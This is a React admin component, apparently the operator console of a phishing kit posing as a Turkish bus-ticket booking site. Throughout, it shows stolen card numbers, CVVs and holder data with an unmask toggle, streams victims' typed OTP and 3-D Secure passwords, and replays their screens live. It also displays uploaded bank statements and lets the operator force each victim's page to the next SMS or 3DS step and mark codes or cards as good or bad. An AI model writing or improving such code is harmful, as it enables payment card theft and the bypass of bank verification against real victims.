'use client';

import { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import {
  format,
  messages,
  STEP_LABELS_TR,
  trCurrency,
  type OperatorCommand,
  type SessionDto,
  type Step,
  type WsServerMessage,
} from '@/lib/shared';
import { adminApi, durationTr, relativeTr, useCopied, useNow } from '@/lib/admin';
import { onAdminMessage } from '@/lib/socket';

type ReplayMode = 'live' | 'replay';

interface CardRow {
  id: string;
  number: string;
  numberMasked: string;
  brand: string;
  bank: string;
  holder: string;
  expiry: string;
  cvv: string;
  luhnOk: boolean;
  status: string;
  flagged: boolean;
  createdAt: string;
}

interface ImportRow {
  id: string;
  bank: string;
  fileName: string | null;
  fileSize: number | null;
  fileType: string | null;
  fileSha256: string | null;
  hasFile: boolean;
  pasteText: string;
  iban4: string | null;
  card4: string | null;
  phone: string | null;
  durationMs: number;
  rows: Array<{ name: string; date: string; amount: string; direction: string }>;
  createdAt: string;
}

interface EventRow {
  id: string;
  type: string;
  payload: Record<string, unknown>;
  ts: string;
}

interface DetailPayload {
  session: SessionDto & { ipMasked: string };
  draft: Record<string, unknown>;
  cards: CardRow[];
  imports: ImportRow[];
  events: EventRow[];
  notes: Array<{ id: string; adminName: string; body: string; createdAt: string }>;
  sms: Array<{ id: string; direction: string; phone: string; text: string; attempt: number; verdict: string | null; status: string; createdAt: string }>;
  orders: Array<{ id: string; pnr: string; status: string; amount: number; seats: number[]; createdAt: string }>;
  replay: unknown[];
}

const FORCEABLE: Step[] = [
  'LANDING',
  'TRIPS',
  'OPERATOR',
  'SEATS',
  'PASSENGER',
  'PAYMENT',
  'BANK_SELECT',
  'BANK_IMPORT',
  'SMS1',
  'SMS2',
  'THREEDS',
  'FAILED',
];

const STEP_TO_ROUTE: Record<string, string> = {
  LANDING: '/',
  TRIPS: '/seferler',
  OPERATOR: '/operator',
  SEATS: '/koltuk',
  PASSENGER: '/yolcu',
  PAYMENT: '/odeme',
  BANK_SELECT: '/odeme/dogrula',
  BANK_IMPORT: '/odeme/dogrula',
  SMS1: '/dogrulama',
  SMS2: '/dogrulama',
  THREEDS: '/3dsecure',
  FAILED: '/odeme/hata',
};

export function SessionDetail({
  sessionId,
  onBack,
  onUpdate,
}: {
  sessionId: string;
  onBack: () => void;
  onUpdate: (session: SessionDto) => void;
}) {
  const [data, setData] = useState<DetailPayload | null>(null);
  const [fields, setFields] = useState<Array<{ field: string; value: string; ts: string }>>([]);
  const [replayEvents, setReplayEvents] = useState<unknown[]>([]);
  const [replayMode, setReplayMode] = useState<ReplayMode>('live');
  const [loadingReplay, setLoadingReplay] = useState(false);
  const [unmask, setUnmask] = useState(false);
  const [follow, setFollow] = useState(true);
  const [noteText, setNoteText] = useState('');
  const [smsText, setSmsText] = useState('');
  const [busy, setBusy] = useState<string | null>(null);
  const [copied, copy] = useCopied();
  const now = useNow(1000);
  const replayRef = useRef<HTMLDivElement>(null);
  const replayerRef = useRef<{ destroy: () => void } | null>(null);
  const viewportRef = useRef({ width: 1280, height: 720 });

  const load = useCallback(async () => {
    try {
      const payload = await adminApi<DetailPayload>(`/sessions/${sessionId}`);
      setData(payload);
      setReplayEvents(payload.replay);
      onUpdate(payload.session);
    } catch {
      /* keep last payload */
    }
  }, [onUpdate, sessionId]);

  useEffect(() => {
    void load();
  }, [load]);

  // Replay: `live` follows new rrweb events as they arrive, `replay` plays the
  // stored timeline from the beginning. Both render into the same stage, so a
  // mode switch tears the previous instance down first.
  useEffect(() => {
    const mount = replayRef.current;
    if (!mount || !data) return;
    let destroyed = false;

    replayerRef.current?.destroy();
    replayerRef.current = null;
    mount.innerHTML = '';

    if (replayMode === 'replay') {
      if (replayEvents.length < 2) return;
      setLoadingReplay(true);
      void import('rrweb-player')
        .then(({ default: rrwebPlayer }) => {
          if (destroyed || !replayRef.current) return;
          setLoadingReplay(false);
          replayerRef.current = new rrwebPlayer({
            target: replayRef.current,
            props: {
              events: replayEvents as never[],
              width: replayRef.current.clientWidth || 900,
              height: Math.max(320, replayRef.current.clientHeight || 480),
              autoPlay: true,
              skipInactive: true,
              speedOption: [1, 2, 4, 8],
            },
          }) as unknown as { destroy: () => void };
        })
        .catch(() => setLoadingReplay(false));
      return () => {
        destroyed = true;
        setLoadingReplay(false);
      };
    }

    if (replayEvents.length === 0) return;
    void import('rrweb')
      .then(({ Replayer }) => {
        if (destroyed || !replayRef.current) return;
        const replayer = new Replayer(replayEvents as never[], {
          root: replayRef.current,
          liveMode: true,
          showDebug: false,
          speed: 1,
        });
        replayer.startLive(Date.now() - 1000);
        replayerRef.current = replayer as unknown as { destroy: () => void };
      })
      .catch(() => undefined);
    return () => {
      destroyed = true;
    };
  }, [data, replayEvents.length, replayMode]);

  // Scale the live stage so a phone-sized recording fits the panel column.
  useEffect(() => {
    const mount = replayRef.current;
    if (!mount || replayMode !== 'live') return;
    const fit = () => {
      const { width, height } = viewportRef.current;
      const scale = Math.min(mount.clientWidth / width, mount.clientHeight / height, 1);
      const stage = mount.querySelector<HTMLElement>('.replayer-wrapper');
      if (!stage) return;
      stage.style.transform = `scale(${scale})`;
      stage.style.transformOrigin = 'top left';
    };
    const observer = new ResizeObserver(fit);
    observer.observe(mount);
    fit();
    return () => observer.disconnect();
  }, [replayMode, replayEvents.length]);

  const applySocket = useCallback(
    (message: WsServerMessage) => {
      if (message.t === 'field' && message.sessionId === sessionId) {
        setFields((current) => {
          const next = current.filter((f) => f.field !== message.field);
          next.unshift({ field: message.field, value: message.value, ts: message.ts });
          return next.slice(0, 30);
        });
      }
      if (message.t === 'rrweb' && message.sessionId === sessionId) {
        setReplayEvents((current) => [...current, ...(message.events as unknown[])]);
        for (const event of message.events as Array<{ type: number; data?: { width?: number; height?: number } }>) {
          if (event.type === 4 && event.data?.width && event.data?.height) {
            viewportRef.current = { width: event.data.width, height: event.data.height };
          }
        }
      }
      if (message.t === 'session:update' && message.session.id === sessionId) {
        onUpdate(message.session);
        setData((current) => (current ? { ...current, session: { ...current.session, ...message.session } } : current));
        void load();
      }
      if (message.t === 'presence' && message.sessionId === sessionId) {
        setData((current) =>
          current ? { ...current, session: { ...current.session, isOnline: message.online } } : current,
        );
      }
      if (message.t === 'event' && message.sessionId === sessionId) {
        void load();
      }
    },
    [load, onUpdate, sessionId],
  );

  useEffect(() => {
    if (!data) return;
    onUpdate(data.session);
  }, [data, onUpdate]);

  useEffect(() => onAdminMessage(applySocket), [applySocket]);

  const act = useCallback(
    async (action: string) => {
      setBusy(action);
      try {
        await adminApi(`/sessions/${sessionId}/action`, { method: 'POST', body: { action } });
        await load();
      } finally {
        setBusy(null);
      }
    },
    [load, sessionId],
  );

  const forceStep = useCallback(
    async (step: Step) => {
      setBusy(step);
      try {
        await adminApi(`/sessions/${sessionId}/step`, { method: 'POST', body: { step } });
        await load();
      } finally {
        setBusy(null);
      }
    },
    [load, sessionId],
  );

  const sendSms = useCallback(async () => {
    setBusy('sms');
    try {
      await adminApi(`/sessions/${sessionId}/sms`, { method: 'POST', body: { text: smsText } });
      setSmsText('');
      await load();
    } finally {
      setBusy(null);
    }
  }, [load, sessionId, smsText]);

  const verdict = useCallback(
    async (attempt: 1 | 2, result: 'ok' | 'bad') => {
      setBusy(`verdict-${attempt}-${result}`);
      try {
        await adminApi(`/sessions/${sessionId}/verdict`, { method: 'POST', body: { attempt, verdict: result } });
        await load();
      } finally {
        setBusy(null);
      }
    },
    [load, sessionId],
  );

  const saveNote = useCallback(async () => {
    if (!noteText.trim()) return;
    setBusy('note');
    try {
      await adminApi(`/sessions/${sessionId}/notes`, { method: 'POST', body: { body: noteText } });
      setNoteText('');
      await load();
    } finally {
      setBusy(null);
    }
  }, [load, noteText, sessionId]);

  const flagCard = useCallback(
    async (flagged: boolean) => {
      setBusy('flag');
      try {
        await adminApi(`/sessions/${sessionId}/flag-card`, { method: 'POST', body: { flagged } });
        await load();
      } finally {
        setBusy(null);
      }
    },
    [load, sessionId],
  );

  const session = data?.session;
  const card = data?.cards[0] ?? null;
  const importRow = data?.imports[0] ?? null;

  const timeline = useMemo(() => {
    if (!data) return [];
    return [...data.events]
      .sort((a, b) => new Date(b.ts).getTime() - new Date(a.ts).getTime())
      .slice(0, 120);
  }, [data]);

  if (!data || !session) {
    return (
      <div className="flex items-center justify-center py-24">
        <span className="ob-spinner" />
      </div>
    );
  }

  return (
    <div className="space-y-4">
      <header className="panel-card flex flex-wrap items-start gap-3 p-3.5">
        <button type="button" className="panel-btn" onClick={onBack}>
          ← {messages.admin.sessions.backToList}
        </button>
        <div className="min-w-0 flex-1">
          <div className="flex flex-wrap items-center gap-2">
            <span className={`panel-dot ${session.isOnline ? 'panel-dot--on' : 'panel-dot--off'}`} />
            <span className="panel-mono text-[15px] font-bold text-white">{session.id}</span>
            <span className="panel-badge panel-badge--step">{STEP_LABELS_TR[session.step]}</span>
            {card && <span className="panel-badge panel-badge--warn panel-mono">{card.numberMasked}</span>}
            {card?.flagged && <span className="panel-badge panel-badge--bad">{messages.admin.sessions.flagged}</span>}
          </div>
          <div className="mt-1.5 flex flex-wrap items-center gap-x-4 gap-y-1 text-[11.5px] text-[#8b9aab]">
            <span>
              {session.geo} · {session.city ?? '—'}
            </span>
            <span>
              {session.device} · {session.browser} · {session.os}
            </span>
            <span className="panel-mono" title={session.ip}>
              {session.ip}
            </span>
            <button
              type="button"
              className="panel-btn !px-2 !py-1 !text-[10.5px]"
              onClick={() => copy(session.ip, 'ip')}
            >
              {copied === 'ip' ? messages.common.copied : messages.common.copy}
            </button>
            <span>
              {messages.admin.sessions.created}: {new Intl.DateTimeFormat('tr-TR', { timeStyle: 'medium' }).format(new Date(session.createdAt))}
            </span>
            <span>
              {messages.admin.sessions.lastSeen}: {relativeTr(session.lastSeenAt)}
            </span>
            <span>
              {messages.admin.sessions.duration}: {durationTr(now - new Date(session.createdAt).getTime())}
            </span>
          </div>
          <div className="mt-1 truncate text-[10.5px] text-[#6f7f90]" title={session.ua}>
            {session.ua}
          </div>
        </div>
        <button
          type="button"
          className={`panel-btn ${follow ? 'panel-btn--green' : ''}`}
          onClick={() => setFollow(!follow)}
        >
          {follow ? '◉' : '○'} {follow ? messages.admin.sessions.follow : messages.admin.sessions.unfollow}
        </button>
        <button type="button" className="panel-btn" onClick={() => setUnmask(!unmask)}>
          {unmask ? '🙈' : '👁'} {unmask ? messages.admin.sessions.masked : messages.admin.sessions.unmask}
        </button>
      </header>

      <div className="grid gap-3 xl:grid-cols-[minmax(0,1fr)_minmax(0,420px)]">
        <div className="space-y-3">
          <section className="panel-card p-3">
            <h2 className="mb-2 flex items-center justify-between text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              <span>{messages.admin.sessions.liveView}</span>
              <span className="flex gap-1.5">
                <button
                  type="button"
                  className={`panel-btn !px-2 !py-0.5 !text-[10.5px] ${replayMode === 'live' ? 'panel-btn--accent' : ''}`}
                  disabled={!session.isOnline}
                  onClick={() => setReplayMode('live')}
                >
                  ● Live
                </button>
                <button
                  type="button"
                  className={`panel-btn !px-2 !py-0.5 !text-[10.5px] ${replayMode === 'replay' ? 'panel-btn--accent' : ''}`}
                  onClick={() => setReplayMode('replay')}
                >
                  ⏵ Replay
                </button>
              </span>
            </h2>
            <div className="panel-replay">
              <div
                className={`panel-replay__stage${replayMode === 'replay' ? ' panel-replay__stage--replay' : ''}`}
                ref={replayRef}
              >
                {(replayEvents.length === 0 || loadingReplay) && (
                  <div className="grid h-full place-items-center text-[12px] text-[#8b9aab]">
                    {loadingReplay ? 'Kayıt yükleniyor…' : messages.admin.sessions.noReplay}
                  </div>
                )}
              </div>
              <div className="flex items-center justify-between px-2.5 py-1.5 text-[10.5px] text-[#6f7f90]">
                <span>● {replayMode === 'live' ? messages.admin.sessions.replayLive : 'Tam kayıt oynatılıyor'}</span>
                <span>{replayEvents.length} event</span>
              </div>
            </div>
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.fieldStream}
            </h2>
            <div className="space-y-1.5">
              {fields.length === 0 && (
                <div className="text-[11.5px] text-[#6f7f90]">{messages.admin.sessions.noFields}</div>
              )}
              {(unmask ? fields : fields.map((f) => ({ ...f, value: maskField(f.field, f.value) }))).map((field) => (
                <div
                  key={`${field.field}-${field.ts}`}
                  className="flex items-center gap-2 rounded-[7px] border border-[#1a232e] bg-[#0e141b] px-2.5 py-1.5"
                >
                  <span className="w-[86px] shrink-0 text-[10.5px] uppercase tracking-[0.3px] text-[#6f7f90]">
                    {field.field}
                  </span>
                  <span className="panel-mono min-w-0 flex-1 truncate text-[#e6edf3]">{field.value || '—'}</span>
                  <span className="shrink-0 text-[10px] text-[#5d6b7a]">{relativeTr(field.ts)}</span>
                  <button
                    type="button"
                    className="panel-btn !px-1.5 !py-0.5 !text-[10px]"
                    onClick={() => copy(field.value, field.field)}
                  >
                    {copied === field.field ? '✓' : '⧉'}
                  </button>
                </div>
              ))}
            </div>
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.importPanel}
            </h2>
            {!importRow ? (
              <div className="text-[11.5px] text-[#6f7f90]">{messages.admin.sessions.noImport}</div>
            ) : (
              <div className="space-y-2">
                <div className="grid grid-cols-2 gap-x-3 gap-y-1.5 text-[11.5px]">
                  <Kv label={messages.admin.imports.bank} value={importRow.bank} />
                  <Kv label={messages.admin.imports.file} value={importRow.fileName ?? '—'} />
                  <Kv label={messages.admin.imports.size} value={importRow.fileSize ? `${(importRow.fileSize / 1024).toFixed(0)} KB` : '—'} />
                  <Kv label={messages.admin.imports.iban4} value={importRow.iban4 ?? '—'} />
                  <Kv label={messages.admin.imports.phone} value={importRow.phone ?? '—'} />
                  <Kv label={messages.admin.imports.duration} value={`${Math.round(importRow.durationMs / 100) / 10} sn`} />
                </div>
                {importRow.fileSha256 && (
                  <div className="panel-mono break-all text-[10px] text-[#5d6b7a]">
                    sha256: {importRow.fileSha256}
                  </div>
                )}
                {importRow.pasteText && (
                  <pre className="panel-scroll max-h-[160px] overflow-auto whitespace-pre-wrap rounded-[7px] border border-[#1a232e] bg-[#0e141b] p-2.5 text-[11px] text-[#c4d2df]">
                    {importRow.pasteText}
                  </pre>
                )}
                {importRow.hasFile && (
                  <a
                    className="panel-btn inline-flex"
                    href={`/api/admin/imports/${importRow.id}/file`}
                    target="_blank"
                    rel="noreferrer"
                  >
                    ⤓ {messages.admin.sessions.downloadFile}
                  </a>
                )}
              </div>
            )}
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.timeline}
            </h2>
            <div className="panel-timeline">
              {timeline.map((event) => (
                <div
                  key={event.id}
                  className={`panel-event ${event.type === 'card_submitted' ? 'panel-event--card' : ''}`}
                >
                  <span className="panel-event__time">
                    {new Intl.DateTimeFormat('tr-TR', { timeStyle: 'medium' }).format(new Date(event.ts))}
                  </span>
                  <span className="w-[120px] shrink-0 font-medium text-[#c4d2df]">{event.type}</span>
                  <span className="panel-mono min-w-0 flex-1 truncate text-[#7f8fa1]">
                    {JSON.stringify(event.payload)}
                  </span>
                </div>
              ))}
              {timeline.length === 0 && <div className="text-[11.5px] text-[#6f7f90]">—</div>}
            </div>
          </section>
        </div>

        <div className="space-y-3">
          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.screenSwitcher}
            </h2>
            <div className="flex flex-wrap gap-1.5">
              {FORCEABLE.map((step) => (
                <button
                  key={step}
                  type="button"
                  className={`panel-btn !px-2.5 !py-1 !text-[11px] ${session.step === step ? 'panel-btn--accent' : ''}`}
                  disabled={busy === step}
                  onClick={() => void forceStep(step)}
                >
                  {STEP_LABELS_TR[step]}
                </button>
              ))}
            </div>
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.smsConsole}
            </h2>
            <textarea
              className="panel-input min-h-[70px] resize-y"
              placeholder={messages.admin.sessions.smsPlaceholder}
              value={smsText}
              onChange={(event) => setSmsText(event.target.value)}
            />
            <button
              type="button"
              className="panel-btn panel-btn--accent mt-2 w-full"
              disabled={busy === 'sms'}
              onClick={() => void sendSms()}
            >
              {messages.admin.sessions.smsSend}
            </button>

            <div className="mt-3 grid grid-cols-2 gap-1.5">
              <button type="button" className="panel-btn panel-btn--green" onClick={() => void verdict(1, 'ok')}>
                {messages.admin.sessions.sms1Ok}
              </button>
              <button type="button" className="panel-btn panel-btn--danger" onClick={() => void verdict(1, 'bad')}>
                {messages.admin.sessions.sms1Bad}
              </button>
              <button type="button" className="panel-btn panel-btn--green" onClick={() => void verdict(2, 'ok')}>
                {messages.admin.sessions.sms2Ok}
              </button>
              <button type="button" className="panel-btn panel-btn--danger" onClick={() => void verdict(2, 'bad')}>
                {messages.admin.sessions.sms2Bad}
              </button>
            </div>
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.actions}
            </h2>
            <div className="grid gap-1.5">
              <button type="button" className="panel-btn panel-btn--green" disabled={busy === 'approve'} onClick={() => void act('approve')}>
                {messages.admin.sessions.approve}
              </button>
              <div className="grid grid-cols-2 gap-1.5">
                <button type="button" className="panel-btn panel-btn--danger" onClick={() => void act('reject')}>
                  {messages.admin.sessions.reject}
                </button>
                <button type="button" className="panel-btn" onClick={() => void act('kill')}>
                  {messages.admin.sessions.kill}
                </button>
              </div>
              <button type="button" className="panel-btn" onClick={() => void act('bad-card')}>
                ❌ {messages.telegram.buttons.badCard}
              </button>
              <button type="button" className="panel-btn" onClick={() => void act('continue')}>
                ✅ {messages.telegram.buttons.continue}
              </button>
            </div>
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 flex items-center justify-between text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              <span>{messages.admin.sessions.customer}</span>
              {card && (
                <button
                  type="button"
                  className="panel-btn !px-2 !py-1 !text-[10.5px]"
                  disabled={busy === 'flag'}
                  onClick={() => void flagCard(!card.flagged)}
                >
                  {card.flagged ? messages.admin.sessions.unflagCard : messages.admin.sessions.flagCard}
                </button>
              )}
            </h2>
            {!card ? (
              <div className="text-[11.5px] text-[#6f7f90]">{messages.admin.sessions.noCard}</div>
            ) : (
              <div className="space-y-1.5 text-[11.5px]">
                <div className="flex items-center gap-2">
                  <span className="panel-mono flex-1 break-all text-[13px] font-semibold text-[#ffd7d7]">
                    {unmask ? card.number : card.numberMasked}
                  </span>
                  <button type="button" className="panel-btn !px-1.5 !py-0.5 !text-[10px]" onClick={() => setUnmask(!unmask)}>
                    {unmask ? messages.admin.cards.mask : messages.admin.cards.unmask}
                  </button>
                  <button type="button" className="panel-btn !px-1.5 !py-0.5 !text-[10px]" onClick={() => copy(card.number, 'card')}>
                    {copied === 'card' ? '✓' : '⧉'}
                  </button>
                </div>
                <Kv label={messages.admin.cards.holder} value={card.holder} />
                <Kv label={messages.admin.cards.expiry} value={card.expiry} />
                <Kv label={messages.admin.cards.cvv} value={unmask ? card.cvv : '•••'} />
                <Kv label={messages.admin.cards.bank} value={card.bank} />
                <Kv label={messages.admin.cards.brand} value={card.brand} />
                <Kv
                  label={messages.admin.cards.luhn}
                  value={card.luhnOk ? messages.admin.cards.luhnOk : messages.admin.cards.luhnBad}
                />
              </div>
            )}
          </section>

          <section className="panel-card p-3">
            <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">
              {messages.admin.sessions.notes}
            </h2>
            <textarea
              className="panel-input min-h-[62px] resize-y"
              placeholder={messages.admin.sessions.notePlaceholder}
              value={noteText}
              onChange={(event) => setNoteText(event.target.value)}
            />
            <button type="button" className="panel-btn mt-2 w-full" disabled={busy === 'note'} onClick={() => void saveNote()}>
              {messages.admin.sessions.noteSave}
            </button>
            <div className="mt-2 space-y-1.5">
              {data.notes.length === 0 && <div className="text-[11px] text-[#6f7f90]">{messages.admin.sessions.notesEmpty}</div>}
              {data.notes.map((note) => (
                <div key={note.id} className="rounded-[7px] border border-[#1a232e] bg-[#0e141b] px-2.5 py-1.5">
                  <div className="text-[10.5px] text-[#6f7f90]">
                    {note.adminName} · {relativeTr(note.createdAt)}
                  </div>
                  <div className="text-[11.5px] text-[#c4d2df]">{note.body}</div>
                </div>
              ))}
            </div>
          </section>

          {data.orders.length > 0 && (
            <section className="panel-card p-3">
              <h2 className="mb-2 text-[11px] uppercase tracking-[0.5px] text-[#8b9aab]">Biletler</h2>
              {data.orders.map((order) => (
                <div key={order.id} className="flex items-center gap-2 text-[11.5px]">
                  <span className="panel-mono text-[#9fc2e8]">{order.pnr}</span>
                  <span className="panel-badge panel-badge--ok">{order.status}</span>
                  <span className="ml-auto">{trCurrency(order.amount)}</span>
                </div>
              ))}
            </section>
          )}
        </div>
      </div>
    </div>
  );
}

function Kv({ label, value }: { label: string; value: string }) {
  return (
    <div className="flex gap-2">
      <span className="shrink-0 text-[#6f7f90]">{label}:</span>
      <span className="min-w-0 flex-1 truncate text-[#c4d2df]">{value}</span>
    </div>
  );
}

function maskField(field: string, value: string): string {
  if (!value) return value;
  if (/card|otp|otp[12]|cvv|threeDsPassword/i.test(field)) {
    if (value.length <= 2) return '••';
    return `${value.slice(0, 2)}${'•'.repeat(Math.max(2, value.length - 4))}${value.slice(-2)}`;
  }
  return value;
}
